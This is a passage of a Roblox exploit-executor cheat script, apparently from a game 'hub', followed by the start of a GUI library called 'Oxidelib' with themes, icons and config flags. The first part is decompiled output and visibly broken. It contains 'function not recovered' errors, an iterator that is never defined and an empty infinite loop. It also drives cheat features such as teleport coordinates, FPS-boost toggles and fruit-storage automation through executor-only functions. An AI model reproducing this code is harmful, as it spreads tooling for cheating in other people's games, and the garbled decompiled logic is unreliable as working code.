		sharedStep()
	end
	local s5_1
	repeat
		table.clear(r2_51)
		s5_1 = getgenv()
		s4 = not not s4
	until s4
	s5_1.FPSBoostStripped = 0
	getgenv().FPSBoostReady = false
	pcall((error("function not recovered")))
end
getgenv().FPSBoostStripped = 0
getgenv().FPSBoostReady = false
local r16_10 = 340896997
local r17_6 = function()
	local s2, s4
	if getgenv().FPSBoost then
		s2 = true
		if getgenv().FPSBoostTextures then
			s4 = true
		else
			s4 = false
		end
	else
		s2 = false
		s4 = s2
	end
	if s2 == r3_38 and s4 == r4_51 then
		return
	end
	if s2 then
		r5_19:Disconnect()
		r5_19 = nil
		r3_38 = false
		r15_10()
		r3_38 = true
		r4_51 = s4
		r14_3()
		r13_11(s4)
		return
	end
	r5_19:Disconnect()
	r5_19 = nil
	r15_10()
	r3_38 = false
	r4_51 = false
end
local r18_5 = getgenv()
r16_10 = bit32.bxor(r16_10, 395871069)
r18_5.RefreshFPSBoost = r17_6
task.spawn(function()
	while task.wait(0.5) do
		pcall(r17_6)
	end
end)
r76_1 = {}
if (game.PlaceId ~= 1730877806) and (game.PlaceId ~= 11424731604) then
	r4_52 = 0
	r5_21 = 0
	r6_20 = tick() + 20
	while true do
		r104_2 = workspace:FindFirstChild("Islands")
		if r104_2 then
			r2_54 = #r104_2:GetChildren()
			if r2_54 > 0 then
				if r2_54 ~= r4_52 then
					r5_21 = 0
					r4_52 = r2_54
				else
					r5_21 += 1
				end
			end
		end
		task.wait(0.5)
		if ((r5_21 >= 3) and (r4_52 > 0)) or (r6_20 < tick()) then
			break
		end
	end
	r104_3 = workspace:FindFirstChild("Islands")
	if r104_3 then
		r26_4, r27_3, r28_2 = ipairs(r104_3:GetChildren())
		stateF464, stateT464, stateC464 = r26_4, r27_3, r28_2
		local loopDone = false
		while not loopDone do
			r27_4, r28_3 = stateF464(stateT464, stateC464)
			if r27_4 ~= nil then
				stateC464 = r27_4
				while true do
					if not (r28_3.Name) then
						break
					end
					if r28_3.Name ~= "" then
						table.insert(r76_1, r28_3.Name)
						t8936_6517_1 = table.pack(v_1())
						if not (t8936_6517_1[1]) then
							loopDone = true
							break
						end
						r28_3 = t8936_6517_1[3]
					else
						t8937_6519_1 = table.pack(v_1())
						if not (t8937_6519_1[1]) then
							loopDone = true
							break
						end
						r28_3 = t8937_6519_1[3]
					end
				end
			else
				break
			end
		end
		table.sort(r76_1)
	end
end
getgenv().TPFixedSpots = getgenv().TPFixedSpots or {}
r29_1, r30_1, r31_1 = pairs({
	["Dressrosa Cafe"] = CFrame.new(8316, 69, 10526),
	["Town of Beginnings"] = CFrame.new(-530, 9, -3402),
	["Shell's Town"] = CFrame.new(-1382, 7, -5107),
})
for r30_2, r31_2 in r29_1, r30_1, r31_1 do
	if getgenv().TPFixedSpots[r30_2] ~= nil then
		continue
	end
	getgenv().TPFixedSpots[r30_2] = r31_2
end
r77 = function(arg1)
	return string.lower(string.gsub(tostring(arg1 or ""), "[^%w]", ""))
end
local r78_1 = function(s28)
	local tPFixedSpots = getgenv().TPFixedSpots
	if tPFixedSpots then
		if s28 ~= nil then
			local s1 = tPFixedSpots[s28]
			if s1 then
				return s1
			end
			local s6 = r77(s28)
			if s6 ~= "" then
				for s2, s3 in pairs(tPFixedSpots) do
					if r77(s2) ~= s6 then
						continue
					end
					return s3
				end
				return nil
			end
			return nil
		end
		return nil
	end
	return nil
end
r5_22 = table.clone(r76_1)
table.insert(r5_22, "Fishman Teleporter")
r32_1, r33_1, r34_1 = pairs(getgenv().TPFixedSpots)
stateF485, stateT485, stateC485 = r32_1, r33_1, r34_1
r33_2, r34_2 = stateF485(stateT485, stateC485)
if r33_2 ~= nil then
	stateC485 = r33_2
	while true do
		r3_40 = false
		r35_1, r36_2, r37_1 = ipairs(r5_22)
		while true do
			r36_1, r37_2 = stateF489(stateT489, stateC489)
			if r36_1 == nil then
				break
			end
			stateC489 = r36_1
			if r77(r37_2) == r77(r33_2) then
				r3_40 = true
				break
			end
		end
		if r3_40 then
			r33_2, r34_2 = stateF485(stateT485, stateC485)
			if r33_2 ~= nil then
				stateC485 = r33_2
				continue
			else
				break
			end
		else
			table.insert(r5_22, r33_2)
			t10817_6602_1 = table.pack(v_1())
			if t10817_6602_1[1] then
				r33_2 = t10817_6602_1[2]
				continue
			else
				break
			end
		end
	end
else
end
table.sort(r5_22)
r2_56 = getgenv()
r6_21 = getgenv().FruitExtraNames
if not (r6_21) then
	r36_1 = "Smoke"
	r6_21 = {
		"Bari",
		"Bomb",
		"Buddha",
		"Dark Root",
		"Dragon",
		"Gomu",
		"Goro",
		"Goru",
		"Gura",
		"Heal",
		"Hie",
		"Horo",
		"Ito",
		"Kage",
		"Kilo",
		"Kira",
		"Magu",
		"Mera",
		"Mero",
		"Mochi",
		"Ope",
		"Paw",
		"Pika",
		"Pteranodon",
		"Soul",
		"Spin",
		"Spring",
		"Suke",
		"Suna",
		r36_1,
		"Tori",
		"Venom",
		"Yami",
		"Yomi",
		"Yuki",
		"Zushi",
	}
end
r2_56.FruitExtraNames = r6_21
r26_5 = function(s34)
	local s33 = tostring(s34 or "")
	local s30 = string.gsub(string.gsub(string.match(s33, "^([^-]+)") or s33, "^%s+", ""), "%s+$", "")
	if s30 == "" then
		return nil
	end
	if not (r65_1 > 7706) then
		return s30
	end
	while true do
	end
end
getgenv().FruitCacheFile = getgenv().FruitCacheFile or "Tensen Hub/fruits.json"
getgenv().FruitNamesSaved = 0
getgenv().FruitNamesLoaded = 0
getgenv().BuildFruitNameSet = function()
	local replicatedStorage = game:GetService("ReplicatedStorage")
	local httpService = game:GetService("HttpService")
	local s11 = {}
	local s14 = false
	pcall(function()
		local SkillCallbacks = replicatedStorage:FindFirstChild("SkillCallbacks")
		if not (SkillCallbacks) then return end
		local DevilFruit = SkillCallbacks:FindFirstChild("DevilFruit")
		if not (DevilFruit) then return end
		for _, t5_1 in ipairs(DevilFruit:GetChildren()) do
			local t7_2 = r26_5(t5_1.Name)
			if t7_2 then
				s11[t7_2] = true
				s14 = true
			end
		end
		return
	end)
	pcall(function()
		local Effects = replicatedStorage:FindFirstChild("Effects")
		if not (Effects) then return end
		local DevilFruits = Effects:FindFirstChild("DevilFruits")
		if not (DevilFruits) then return end
		for _, t4_1 in ipairs(DevilFruits:GetChildren()) do
			if t4_1.Name ~= "" then
				s11[t4_1.Name] = true
				s14 = true
			end
			local t6_2 = r26_5(t4_1.Name)
			if t6_2 then
				s11[t6_2] = true
			end
		end
		return
	end)
	pcall(function()
		if not (isfile(getgenv().FruitCacheFile)) then return end
		local t7 = httpService:JSONDecode(readfile(getgenv().FruitCacheFile))
		if type(t7) ~= "table" then
			return
		end
		for _, t4_1 in ipairs(t7) do
			if type(t4_1) == "string" and t4_1 ~= "" then
				s11[t4_1] = true
				getgenv().FruitNamesLoaded = (getgenv().FruitNamesLoaded or 0) + 1
			end
		end
		return
	end)
	for _, s4_1 in ipairs(getgenv().FruitExtraNames or {}) do
		if s4_1 ~= "" then
			s11[s4_1] = true
		end
	end
	if s14 then
		pcall(function()
			local t6 = {}
			for s4_2 in pairs(s11) do
				table.insert(t6, s4_2)
			end
			table.sort(t6)
			local jSONEncode = httpService.JSONEncode
			writefile(getgenv().FruitCacheFile, jSONEncode(httpService, t6))
			getgenv().FruitNamesSaved = #t6
		end)
		return s11
	end
	return s11
end
r25_5 = {}
r4_55 = {}
for r39_2, r40_3 in pairs(getgenv().BuildFruitNameSet()) do
	r2_58 = r26_5(r39_2)
	if not ((r2_58) and not (r4_55[r2_58])) then
		continue
	end
	r4_55[r2_58] = true
	table.insert(r25_5, r2_58)
end
table.sort(r25_5)
getgenv().SelectedFruitToStore = r73_2(getgenv().SelectedFruitToStore or {})
r27_5 = (function()
	local TweenService = game:GetService("TweenService")
	local UserInputService = game:GetService("UserInputService")
	local GuiService = game:GetService("GuiService")
	local Players = game:GetService("Players")
	local Stats = game:GetService("Stats")
	local RunService = game:GetService("RunService")
	local AssetService = game:GetService("AssetService")
	local TextService = game:GetService("TextService")
	local HttpService = game:GetService("HttpService")
	local Workspace = game:GetService("Workspace")

	local TWEEN = TweenInfo.new(0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
	local NOTIFICATION_TWEEN = TweenInfo.new(0.18, Enum.EasingStyle.Quart, Enum.EasingDirection.Out)
	local PROFILE_TWEEN = TweenInfo.new(0.32, Enum.EasingStyle.Quart, Enum.EasingDirection.Out)

	local ICONS = {
		home = "rbxassetid://4562959382",
		dashboard = "rbxassetid://115870883170035",
		search = "rbxassetid://18733177504",
		settings = "rbxassetid://4738901432",
		gear = "rbxassetid://117427252698455",
		menu = "rbxassetid://10734896206",
		list = "rbxassetid://10709790373",
		grid = "rbxassetid://10734950309",
		sliders = "rbxassetid://10734897102",
		swords = "rbxassetid://10747384394",
		sword = "rbxassetid://10747384394",
		combat = "rbxassetid://10747384394",
		shield = "rbxassetid://98206735878224",
		target = "rbxassetid://123292899197910",
		crosshair = "rbxassetid://10723434538",
		aim = "rbxassetid://10723434538",
		bolt = "rbxassetid://79160363518966",
		lightning = "rbxassetid://125222658692748",
		zap = "rbxassetid://79160363518966",
		fire = "rbxassetid://10723415285",
		flame = "rbxassetid://10723415285",
		star = "rbxassetid://10734924532",
		sparkle = "rbxassetid://10723422246",
		player = "rbxassetid://82179723353246",
		user = "rbxassetid://10747387118",
		person = "rbxassetid://77052607579460",
		users = "rbxassetid://10747387298",
		team = "rbxassetid://10747387298",
		group = "rbxassetid://10747387298",
		eye = "rbxassetid://131012605615689",
		visible = "rbxassetid://10709790644",
		visuals = "rbxassetid://10709790644",
		render = "rbxassetid://10709790644",
		esp = "rbxassetid://10709790644",
		eyeoff = "rbxassetid://10709790497",
		hidden = "rbxassetid://10709790497",
		globe = "rbxassetid://13567318216",
		world = "rbxassetid://10709778567",
		compass = "rbxassetid://10709790373",
		map = "rbxassetid://84513890895579",
		move = "rbxassetid://10723422998",
		arrows = "rbxassetid://10723422998",
		heart = "rbxassetid://10723415389",
		like = "rbxassetid://10723415389",
		bell = "rbxassetid://10723345067",
		notification = "rbxassetid://10723345067",
		alert = "rbxassetid://10723345067",
		info = "rbxassetid://10723415389",
		about = "rbxassetid://10723415389",
		help = "rbxassetid://10723415389",
		warning = "rbxassetid://10747387522",
		caution = "rbxassetid://10747387522",
		check = "rbxassetid://5180860280",
		checkmark = "rbxassetid://5180860280",
		lock = "rbxassetid://10723417148",
		unlock = "rbxassetid://10723422607",
		power = "rbxassetid://10723422754",
		toggle = "rbxassetid://10723422754",
		refresh = "rbxassetid://10723417783",
		folder = "rbxassetid://10709791437",
		file = "rbxassetid://10709791258",
		save = "rbxassetid://10709791258",
		download = "rbxassetid://10709790497",
		clipboard = "rbxassetid://10709751190",
		chat = "rbxassetid://10723345037",
		message = "rbxassetid://10723345037",
		play = "rbxassetid://10723422607",
		music = "rbxassetid://10723421745",
		volume = "rbxassetid://10723421745",
		camera = "rbxassetid://10709778567",
		image = "rbxassetid://10709791437",
		clock = "rbxassetid://10723345037",
		time = "rbxassetid://10723345037",
		timer = "rbxassetid://10723345037",
		wrench = "rbxassetid://100244385350031",
		tool = "rbxassetid://10734950309",
		code = "rbxassetid://10709751190",
		terminal = "rbxassetid://10709751190",
		script = "rbxassetid://10709751190",
		bug = "rbxassetid://10723415903",
		debug = "rbxassetid://10723415903",
		layers = "rbxassetid://10723417148",
		inventory = "rbxassetid://14118896735",
		backpack = "rbxassetid://10723415285",
		box = "rbxassetid://10723415285",
		package = "rbxassetid://10723415285",
		gift = "rbxassetid://10723415389",
		crown = "rbxassetid://10734924532",
		gem = "rbxassetid://10723421745",
		coin = "rbxassetid://13522871708",
		magic = "rbxassetid://11111111111",
		wand = "rbxassetid://10734924532",
		potion = "rbxassetid://10723415285",
		skull = "rbxassetid://10747384394",
		death = "rbxassetid://10747384394",
		gamepad = "rbxassetid://10723422998",
		controller = "rbxassetid://10723422998",
		teleport = "rbxassetid://10090587519",
		speed = "rbxassetid://11111111111",
		running = "rbxassetid://10723422998",
		favorite = "rbxassetid://10734924532",
	}

	local NOTIFICATION_STYLES = {
		info = { Name = "Info", Color = Color3.fromRGB(118, 151, 194), Icon = "rbxassetid://10723345067" },
		success = { Name = "Success", Color = Color3.fromRGB(105, 166, 124), Icon = "rbxassetid://5180860280" },
		warning = { Name = "Warning", Color = Color3.fromRGB(190, 154, 84), Icon = "rbxassetid://10747387522" },
		error = { Name = "Error", Color = Color3.fromRGB(190, 99, 99), Icon = "rbxassetid://10747387522" },
	}

	local C = {
		WindowBg = Color3.fromRGB(20, 20, 20),
		CardBg = Color3.fromRGB(24, 24, 24),
		Border = Color3.fromRGB(35, 35, 35),
		Element = Color3.fromRGB(31, 31, 31),
		ElementHover = Color3.fromRGB(38, 38, 38),
		Badge = Color3.fromRGB(42, 42, 42),
		BadgeIdle = Color3.fromRGB(34, 34, 34),
		NavActive = Color3.fromRGB(30, 30, 30),
		NavHover = Color3.fromRGB(26, 26, 26),
		PillActive = Color3.fromRGB(36, 36, 36),
		White = Color3.fromRGB(255, 255, 255),
		TextGray = Color3.fromRGB(154, 154, 154),
		TextDim = Color3.fromRGB(139, 139, 139),
		KnobOff = Color3.fromRGB(85, 85, 85),
		KnobOn = Color3.fromRGB(17, 17, 17),
		TrackBg = Color3.fromRGB(43, 43, 43),
		Placeholder = Color3.fromRGB(86, 86, 86),
		HotbarBg = Color3.fromRGB(24, 24, 24),
		HotbarBorder = Color3.fromRGB(35, 35, 35),
		HotbarActive = Color3.fromRGB(31, 31, 31),
		HotbarHover = Color3.fromRGB(38, 38, 38),
		HotbarDot = Color3.fromRGB(220, 220, 220),
		Accent = Color3.fromRGB(167, 200, 244),
		AccentDim = Color3.fromRGB(26, 46, 74),
		AccentText = Color3.fromRGB(10, 16, 26),
		KnobAccent = Color3.fromRGB(16, 22, 32),
	}

	local THEMES = {
		Dark = table.clone(C),
		Light = {
			WindowBg = Color3.fromRGB(245, 245, 245),
			CardBg = Color3.fromRGB(249, 249, 249),
			Border = Color3.fromRGB(218, 218, 218),
			Element = Color3.fromRGB(235, 235, 235),
			ElementHover = Color3.fromRGB(229, 229, 229),
			Badge = Color3.fromRGB(224, 224, 224),
			BadgeIdle = Color3.fromRGB(232, 232, 232),
			NavActive = Color3.fromRGB(238, 238, 238),
			NavHover = Color3.fromRGB(242, 242, 242),
			PillActive = Color3.fromRGB(226, 226, 226),
			White = Color3.fromRGB(20, 20, 20),
			TextGray = Color3.fromRGB(84, 84, 84),
			TextDim = Color3.fromRGB(105, 105, 105),
			KnobOff = Color3.fromRGB(150, 150, 150),
			KnobOn = Color3.fromRGB(250, 250, 250),
			TrackBg = Color3.fromRGB(210, 210, 210),
			Placeholder = Color3.fromRGB(135, 135, 135),
			HotbarBg = Color3.fromRGB(249, 249, 249),
			HotbarBorder = Color3.fromRGB(218, 218, 218),
			HotbarActive = Color3.fromRGB(235, 235, 235),
			HotbarHover = Color3.fromRGB(229, 229, 229),
			HotbarDot = Color3.fromRGB(60, 60, 60),
			Accent = Color3.fromRGB(94, 148, 214),
			AccentDim = Color3.fromRGB(198, 220, 248),
			AccentText = Color3.fromRGB(255, 255, 255),
			KnobAccent = Color3.fromRGB(255, 255, 255),
		},
		OLED = {
			WindowBg = Color3.fromRGB(0, 0, 0),
			CardBg = Color3.fromRGB(5, 5, 5),
			Border = Color3.fromRGB(25, 25, 25),
			Element = Color3.fromRGB(12, 12, 12),
			ElementHover = Color3.fromRGB(20, 20, 20),
			Badge = Color3.fromRGB(28, 28, 28),
			BadgeIdle = Color3.fromRGB(16, 16, 16),
			NavActive = Color3.fromRGB(9, 9, 9),
			NavHover = Color3.fromRGB(6, 6, 6),
			PillActive = Color3.fromRGB(22, 22, 22),
			White = Color3.fromRGB(255, 255, 255),
			TextGray = Color3.fromRGB(165, 165, 165),
			TextDim = Color3.fromRGB(125, 125, 125),
			KnobOff = Color3.fromRGB(75, 75, 75),
			KnobOn = Color3.fromRGB(3, 3, 3),
			TrackBg = Color3.fromRGB(32, 32, 32),
			Placeholder = Color3.fromRGB(90, 90, 90),
			HotbarBg = Color3.fromRGB(5, 5, 5),
			HotbarBorder = Color3.fromRGB(25, 25, 25),
			HotbarActive = Color3.fromRGB(12, 12, 12),
			HotbarHover = Color3.fromRGB(20, 20, 20),
			HotbarDot = Color3.fromRGB(200, 200, 200),
			Accent = Color3.fromRGB(178, 210, 250),
			AccentDim = Color3.fromRGB(16, 32, 56),
			AccentText = Color3.fromRGB(5, 9, 16),
			KnobAccent = Color3.fromRGB(8, 12, 20),
		},
	}

	local REVERSE = {}
	local function rebuildReverse()
		table.clear(REVERSE)
		for key, color in pairs(C) do
			REVERSE[color:ToHex()] = key
		end
	end
	rebuildReverse()

	local BG = {}
	BG.ACCENT_KEYS = { "Accent", "AccentDim", "AccentText", "KnobAccent" }
	BG.themeAccent = {}
	for _, key in ipairs(BG.ACCENT_KEYS) do
		BG.themeAccent[key] = C[key]
	end

	local function tween(inst, props)
		TweenService:Create(inst, TWEEN, props):Play()
	end
	local function paint(inst, prop, key, instant)
		inst:SetAttribute("Theme_" .. prop, key)
		if instant then
			inst[prop] = C[key]
		else
			tween(inst, { [prop] = C[key] })
		end
		if prop == "BackgroundColor3" and BG.onPaint then
			BG.onPaint(inst)
		end
	end
	local function make(className, props)
		local inst = Instance.new(className)
		if inst:IsA("GuiObject") then
			inst.BorderSizePixel = 0
			inst.BackgroundColor3 = C.WindowBg
		end
		if inst:IsA("GuiButton") then
			inst.AutoButtonColor = false
		end
		if inst:IsA("TextLabel") or inst:IsA("TextButton") or inst:IsA("TextBox") then
			inst.Font = Enum.Font.Gotham
			inst.TextColor3 = C.White
			inst.TextSize = 13
		end
		for k, v in pairs(props) do
			if k ~= "Parent" then
				inst[k] = v
			end
		end
		if inst:IsA("GuiObject") then
			local key = REVERSE[inst.BackgroundColor3:ToHex()]
			if key then
				inst:SetAttribute("Theme_BackgroundColor3", key)
			end
		end
		if inst:IsA("TextLabel") or inst:IsA("TextButton") or inst:IsA("TextBox") then
			local key = REVERSE[inst.TextColor3:ToHex()]
			if key then
				inst:SetAttribute("Theme_TextColor3", key)
			end
		end
		if inst:IsA("TextBox") then
			local key = REVERSE[inst.PlaceholderColor3:ToHex()]
			if key then
				inst:SetAttribute("Theme_PlaceholderColor3", key)
			end
		end
		if inst:IsA("ScrollingFrame") then
			local key = REVERSE[inst.ScrollBarImageColor3:ToHex()]
			if key then
				inst:SetAttribute("Theme_ScrollBarImageColor3", key)
			end
		end
		if inst:IsA("UIStroke") then
			local key = REVERSE[inst.Color:ToHex()]
			if key then
				inst:SetAttribute("Theme_Color", key)
			end
		end
		inst.Parent = props.Parent
		return inst
	end

	local function corner(parent, radius)
		return make("UICorner", { CornerRadius = UDim.new(0, radius), Parent = parent })
	end
	local function circle(parent)
		return make("UICorner", { CornerRadius = UDim.new(1, 0), Parent = parent })
	end
	local function stroke(parent, color)
		return make("UIStroke", {
			Color = color or C.Border,
			Thickness = 1,
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
			Parent = parent,
		})
	end
	local function pad(parent, top, bottom, left, right)
		return make("UIPadding", {
			PaddingTop = UDim.new(0, top),
			PaddingBottom = UDim.new(0, bottom),
			PaddingLeft = UDim.new(0, left),
			PaddingRight = UDim.new(0, right),
			Parent = parent,
		})
	end

	local function refreshEdgeGradient(g)
		local edgeKey = g:GetAttribute("ThemeGradient_Edge")
		if not edgeKey then
			return
		end
		local edge = C[edgeKey]
		if not edge then
			return
		end
		local midKey = g:GetAttribute("ThemeGradient_Mid")
		if midKey then
			local mid = C[midKey]
			if not mid then
				return
			end
			local span = math.clamp(tonumber(g:GetAttribute("ThemeGradient_Span")) or 0.15, 0.02, 0.49)
			g.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, edge),
				ColorSequenceKeypoint.new(span, mid),
				ColorSequenceKeypoint.new(1 - span, mid),
				ColorSequenceKeypoint.new(1, edge),
			})
		else
			g.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0.00, edge),
				ColorSequenceKeypoint.new(0.42, edge),
				ColorSequenceKeypoint.new(0.50, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(0.58, edge),
				ColorSequenceKeypoint.new(1.00, edge),
			})
		end
	end

	local function refreshVerticalFade(g)
		local topKey = g:GetAttribute("ThemeGradient_Top")
		local bottomKey = g:GetAttribute("ThemeGradient_Bottom")
		if not (topKey and bottomKey) then
			return
		end
		local top = C[topKey]
		local bottom = C[bottomKey]
		if not (top and bottom) then
			return
		end
		local strength = math.clamp(tonumber(g:GetAttribute("ThemeGradient_Strength")) or 1, 0, 1)
		if strength < 1 then
			bottom = top:Lerp(bottom, strength)
		end
		g.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, top),
			ColorSequenceKeypoint.new(1, bottom),
		})
	end

	local function edgeAccentGradient(parent, edgeKey, midKey, span)
		local g = make("UIGradient", { Rotation = 0, Parent = parent })
		g:SetAttribute("ThemeGradient_Edge", edgeKey or "Accent")
		g:SetAttribute("ThemeGradient_Mid", midKey or "Border")
		g:SetAttribute("ThemeGradient_Span", span or 0.15)
		refreshEdgeGradient(g)
		return g
	end
	local function autoOrder(inst)
		inst.LayoutOrder = #inst.Parent:GetChildren()
	end
	local function isInside(gui, pos)
		local p, s = gui.AbsolutePosition, gui.AbsoluteSize
		return pos.X >= p.X and pos.X <= p.X + s.X and pos.Y >= p.Y and pos.Y <= p.Y + s.Y
	end
	local function fire(callback, ...)
		if typeof(callback) == "function" then
			task.spawn(callback, ...)
		end
	end
	local function normalizeAssetId(value)
		if value == nil or value == "" then
			return "rbxassetid://114345069590059"
		end
		if type(value) == "number" then
			return "rbxassetid://" .. tostring(math.floor(value))
		end
		local text = tostring(value)
		if string.match(text, "^rbxassetid://") or string.match(text, "^rbxthumb://") or string.match(text, "^https?://") then
			return text
		end
		local id = string.match(text, "%d+")
		return id and ("rbxassetid://" .. id) or "rbxassetid://114345069590059"
	end

	local function resolveIcon(value)
		if value == nil or value == "" then
			return nil, nil
		end
		local str = tostring(value)
		local key = string.lower(str)
		if ICONS[key] then
			return "image", ICONS[key]
		end
		if string.match(str, "^rbxassetid://") or string.match(str, "^rbxthumb://") or string.match(str, "^https?://") then
			return "image", str
		end
		if tonumber(str) then
			return "image", "rbxassetid://" .. str
		end
		local numId = string.match(str, "%d+")
		if numId and #numId > 5 then
			return "image", "rbxassetid://" .. numId
		end
		return "text", string.upper(string.sub(str, 1, 1))
	end

	local function getNotificationStyle(kind)
		return NOTIFICATION_STYLES[string.lower(tostring(kind or "Info"))] or NOTIFICATION_STYLES.info
	end
	local function guiVisible(gui)
		local node = gui
		while node and node:IsA("GuiObject") do
			if not node.Visible then
				return false
			end
			node = node.Parent
		end
		return true
	end

	local function makeDraggable(frame, blockers, onStart, onEnd)
		local dragging = false
		local dragStart, startPos
		frame.InputBegan:Connect(function(input)
			if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
				return
			end
			local pos = Vector2.new(input.Position.X, input.Position.Y)
			for _, gui in ipairs(blockers) do
				if guiVisible(gui) and isInside(gui, pos) then
					return
				end
			end
			dragging = true
			dragStart = input.Position
			startPos = frame.Position
			if typeof(onStart) == "function" then
				onStart()
			end
			input.Changed:Connect(function()
				if not (input.UserInputState == Enum.UserInputState.End and dragging) then
					return
				end
				dragging = false
				if typeof(onEnd) == "function" then
					onEnd()
				end
			end)
		end)
		return (
			UserInputService.InputChanged:Connect(function(input)
				if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
					local delta = input.Position - dragStart
					frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
				end
			end)
		)
	end

	local function sortIcon(parent)
		local holder = make("Frame", {
			BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(1, 0.5),
			Position = UDim2.new(1, -7, 0.5, 0),
			Size = UDim2.fromOffset(9, 7),
			Parent = parent,
		})
		for i, width in ipairs({ 9, 7, 5 }) do
			make("Frame", {
				Position = UDim2.fromOffset(0, (i - 1) * 3),
				Size = UDim2.fromOffset(width, 1),
				BackgroundColor3 = C.TextDim,
				Parent = holder,
			})
		end
		return holder
	end

	local function inputIcon(parent)
		local holder = make("Frame", {
			BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(1, 0.5),
			Position = UDim2.new(1, -7, 0.5, 0),
			Size = UDim2.fromOffset(10, 10),
			Parent = parent,
		})
		local box = make("Frame", { BackgroundTransparency = 1, Size = UDim2.fromScale(1, 1), Parent = holder })
		corner(box, 2)
		stroke(box, C.TextDim)
		make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(1, 4),
			BackgroundColor3 = C.TextDim,
			Parent = holder,
		})
		return holder
	end

	local function createIconElement(parent, iconType, iconValue, size, zindex)
		size = size or 10
		zindex = zindex or 6
		if iconType == "image" then
			return make("ImageLabel", {
				Image = iconValue,
				BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromScale(0.5, 0.5),
				Size = UDim2.fromOffset(size, size),
				ScaleType = Enum.ScaleType.Fit,
				ImageColor3 = C.TextGray,
				ZIndex = zindex,
				Parent = parent,
			})
		end
		return make("TextLabel", {
			Text = iconValue or "?",
			Font = Enum.Font.GothamBold,
			TextSize = math.floor(size * 0.7),
			TextColor3 = C.TextGray,
			BackgroundTransparency = 1,
			Size = UDim2.fromScale(1, 1),
			ZIndex = zindex,
			Parent = parent,
		})
	end

	local Library = {
		Version = "1.0.0",
		Themes = THEMES,
		Icons = ICONS,
		DefaultLogo = "rbxassetid://114345069590059",
		Flags = {},
		ConfigFolder = "Oxidelib/configs",
		BackgroundFolder = "Oxidelib/backgrounds",
		_windows = {},
		_windowObjects = {},
		_currentTheme = "Dark",
	}
	local Window = {}
	Window.__index = Window
	local Tab = {}
	Tab.__index = Tab
	local SubTab = {}
	SubTab.__index = SubTab

	local function trackConn(window, conn)
		if window and window._connections and conn then
			table.insert(window._connections, conn)
		end
		return conn
	end

	local function registerFlag(flag, kind, api)
		if flag ~= nil and api then
			Library.Flags[tostring(flag)] = { kind = kind, api = api }
		end
		return api
	end

	local THEME_PROPS = { "BackgroundColor3", "TextColor3", "PlaceholderColor3", "ScrollBarImageColor3", "Color", "ImageColor3" }

	function BG.repaint(info)
		rebuildReverse()
		for _, gui in ipairs(Library._windows) do
			if not (gui and gui.Parent) then
				continue
			end
			for _, inst in ipairs(gui:GetDescendants()) do
				if inst:IsA("UIGradient") then
					refreshEdgeGradient(inst)
					refreshVerticalFade(inst)
				end
				local goal
				for _, prop in ipairs(THEME_PROPS) do
					local key = inst:GetAttribute("Theme_" .. prop)
					if key and C[key] then
						goal = goal or {}
						goal[prop] = C[key]
					end
				end
				if goal then
					TweenService:Create(inst, info or TWEEN, goal):Play()
				end
			end
		end
		for _, win in ipairs(Library._windowObjects) do
			if win._hotbar and BG.paintHotbar then
				BG.paintHotbar(win)
			end
		end
	end

	function Library:SetTheme(theme)
		local themeName = nil
		if type(theme) == "string" then
			themeName = theme
			theme = THEMES[theme]
			if not theme then
				warn(("[Oxidelib] unknown theme %q"):format(themeName))
				return false
			end
		elseif type(theme) ~= "table" then
			warn("[Oxidelib] SetTheme expects a built-in theme name or theme table")
			return false
		end
		for key in pairs(C) do
			local value = theme[key]
			if value ~= nil and typeof(value) ~= "Color3" then
				warn(("[Oxidelib] theme key %s must be a Color3"):format(key))
				return false
			end
		end
		for key, value in pairs(BG.themeAccent) do
			C[key] = value
		end
		for key in pairs(C) do
			local value = theme[key]
			if value ~= nil then
				C[key] = value
			end
		end
		for _, key in ipairs(BG.ACCENT_KEYS) do
			BG.themeAccent[key] = C[key]
		end
		if BG.accentColor then
			BG.useAccent(BG.accentColor)
		end
		Library._currentTheme = themeName or "Custom"
		BG.repaint()
		return true
	end

	function Library:GetTheme()
		return Library._currentTheme
	end
	function Library:GetColor(key)
		return C[key]
	end
	function Library:SetAccentFromBackground(v)
		Library.AccentFromBackground = v ~= false
		BG.note({ match = Library.AccentFromBackground })
		BG.syncAccent()
		return Library.AccentFromBackground
	end
	function Library:GetIcons()
		return ICONS
	end
	function Library:GetIcon(name)
		return ICONS[string.lower(tostring(name or ""))]
	end

	function Library:GetFlag(flag, default)
		local entry = Library.Flags[tostring(flag)]
		if not entry or not entry.api or not entry.api.Get then
			return default
		end
		local ok, value = pcall(entry.api.Get, entry.api)
		if ok and value ~= nil then
			return value
		end
		return default
	end

	function Library:SetFlag(flag, value)
		local entry = Library.Flags[tostring(flag)]
		if not entry or not entry.api or not entry.api.Set then
			return false
		end
		pcall(entry.api.Set, entry.api, value)
		return true
	end

	function Library:GetConfig()
		local data = {}
		for flag, entry in pairs(Library.Flags) do
			local api = entry.api
			if not api then
				continue
			end
			local ok, value
			if entry.kind == "color" and api.GetHex then
				ok, value = pcall(api.GetHex, api)
			elseif api.Get then
				ok, value = pcall(api.Get, api)
			end
			if not (ok and value ~= nil) then
				continue
			end
			if entry.kind == "keybind" then
				data[flag] = (typeof(value) == "EnumItem") and value.Name or false
			else
				data[flag] = value
			end
		end
		return data
	end

	function Library:LoadConfigData(data)
		if type(data) ~= "table" then
			return false
		end
		for flag, value in pairs(data) do
			local entry = Library.Flags[tostring(flag)]
			if not (entry and entry.api and entry.api.Set) then
				continue
			end
			if entry.kind == "keybind" then
				local key = nil
				if type(value) == "string" then
					pcall(function()
						key = Enum.KeyCode[value]
					end)
				end
				pcall(entry.api.Set, entry.api, key)
			else
